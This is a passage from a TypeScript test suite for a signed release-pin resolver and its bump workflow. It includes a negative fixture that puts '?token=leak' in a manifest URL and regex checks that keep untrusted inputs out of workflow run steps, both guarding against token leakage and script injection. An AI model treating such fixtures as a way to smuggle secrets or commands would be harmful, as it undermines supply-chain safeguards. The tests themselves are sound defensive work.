        errorPattern: /release\.json runtimes must be object/,
      },
      {
        name: "query string URL in signed manifest kit",
        requestedVersion: SYNTHETIC_TARGET_VERSION,
        opts: {
          version: SYNTHETIC_TARGET_VERSION,
          mutateManifest: (m) => {
            const kits = m.kits as Record<string, Record<string, unknown>>;
            kits["linux-x64"].url =
              `https://releases.heylinger.com/cli/localmodels/${SYNTHETIC_TARGET_VERSION}/linux-x64.tgz?token=leak`;
          },
        },
        errorPattern: /query strings and fragments are forbidden/,
      },
    ];

    for (const tc of cases) {
      const root = await createRepoFixture();
      const before = await snapshotFiles(root, PINNED_FILES);
      const bundle = buildSyntheticRelease(tc.opts);
      const { baseUrl } = await startFeedServer({
        [tc.requestedVersion]: bundle,
      });

      await expect(
        runResolve(
          [
            "--version",
            tc.requestedVersion,
            "--feed-base-url",
            baseUrl,
            "--root",
            root,
          ],
          { publicKeys: bundle.publicKeys },
        ),
        `case: ${tc.name}`,
      ).rejects.toThrow(tc.errorPattern);

      const after = await snapshotFiles(root, PINNED_FILES);
      for (const rel of PINNED_FILES) {
        expect(Buffer.compare(before[rel], after[rel]), tc.name).toBe(0);
      }
    }
  });
});

describe("bump-localmodels-pin.yml workflow schema, security, and CLI offline check", () => {
  interface WorkflowStep {
    name?: string;
    id?: string;
    run?: string;
    env?: Record<string, string>;
  }
  interface ParsedWorkflow {
    on: {
      workflow_dispatch?: {
        inputs?: Record<
          string,
          { type?: string; required?: boolean; default?: unknown }
        >;
      };
    };
    permissions?: Record<string, string>;
    jobs: Record<
      string,
      { permissions?: Record<string, string>; steps?: WorkflowStep[] }
    >;
  }

  it("validates bump-localmodels-pin.yml inputs, trust-boundary copy, P2 bot-token fallback, P3 per-base branch, and CodeQL safety", async () => {
    const raw = await readFile(
      path.join(REPO_ROOT, ".github/workflows/bump-localmodels-pin.yml"),
      "utf8",
    );
    const wf = YAML.parse(raw) as ParsedWorkflow;

    expect(wf.permissions).toEqual({});
    const inputs = wf.on.workflow_dispatch?.inputs ?? {};
    expect(inputs.version?.required).toBe(true);
    expect(inputs.allow_prerelease?.type).toBe("boolean");
    expect(inputs.allow_prerelease?.default).toBe(false);
    expect(inputs.allow_script_body_changes?.type).toBe("boolean");
    expect(inputs.allow_script_body_changes?.default).toBe(false);
    expect(inputs.base_branch?.default).toBe("main");

    const job = wf.jobs.bump;
    expect(job.permissions).toEqual({
      contents: "write",
      "pull-requests": "write",
    });

    for (const step of job.steps ?? []) {
      if (!step.run) continue;
      expect(step.run).not.toMatch(/\$\{\{\s*inputs\./);
      expect(step.run).not.toMatch(/\$\{\{\s*github\.event\./);
    }

    const allRuns = (job.steps ?? []).map((s) => s.run ?? "").join("\n");
    expect(allRuns).toContain("--allow-script-body-changes");
    expect(allRuns).toContain("sanitized_base");
    expect(allRuns).toContain(
      "chore/bump-localmodels-${version}-${sanitized_base}",
    );
    expect(allRuns).toContain(
      "Unsigned origin files (require human diff review)",
    );
    expect(allRuns).toContain("LINGER_PR_BOT_TOKEN");
    expect(allRuns).toContain("Close and reopen the PR");
    expect(allRuns).toContain("TestDesktopKitInstallsRuntimesTheDaemonAccepts");

    const pushStep = (job.steps ?? []).find((s) =>
      (s.name ?? "").includes("Push branch"),
    );
    expect(pushStep?.env?.GH_TOKEN).toBe(
      "${{ secrets.LINGER_PR_BOT_TOKEN || github.token }}",
    );
    expect(pushStep?.env?.HAS_PR_BOT_TOKEN).toBe(
      "${{ secrets.LINGER_PR_BOT_TOKEN != '' }}",
    );
  });

  it("verifies committed repository pins via CLI --check offline", async () => {
    const { stdout } = await execFileAsync(process.execPath, [
      RESOLVE_SCRIPT,
      "--check",
    ]);
    expect(stdout).toContain("Verified local localmodels pins");
  });

  it("rejects empty and oversized manifest payloads", () => {
    expect(() =>
      verifySignedPinManifest(Buffer.alloc(0), "A".repeat(88)),
    ).toThrow(/manifest_too_large/);
    expect(() =>
      verifySignedPinManifest(Buffer.alloc(300 * 1024, 0x20), "A".repeat(88)),
    ).toThrow(/manifest_too_large/);
  });
});
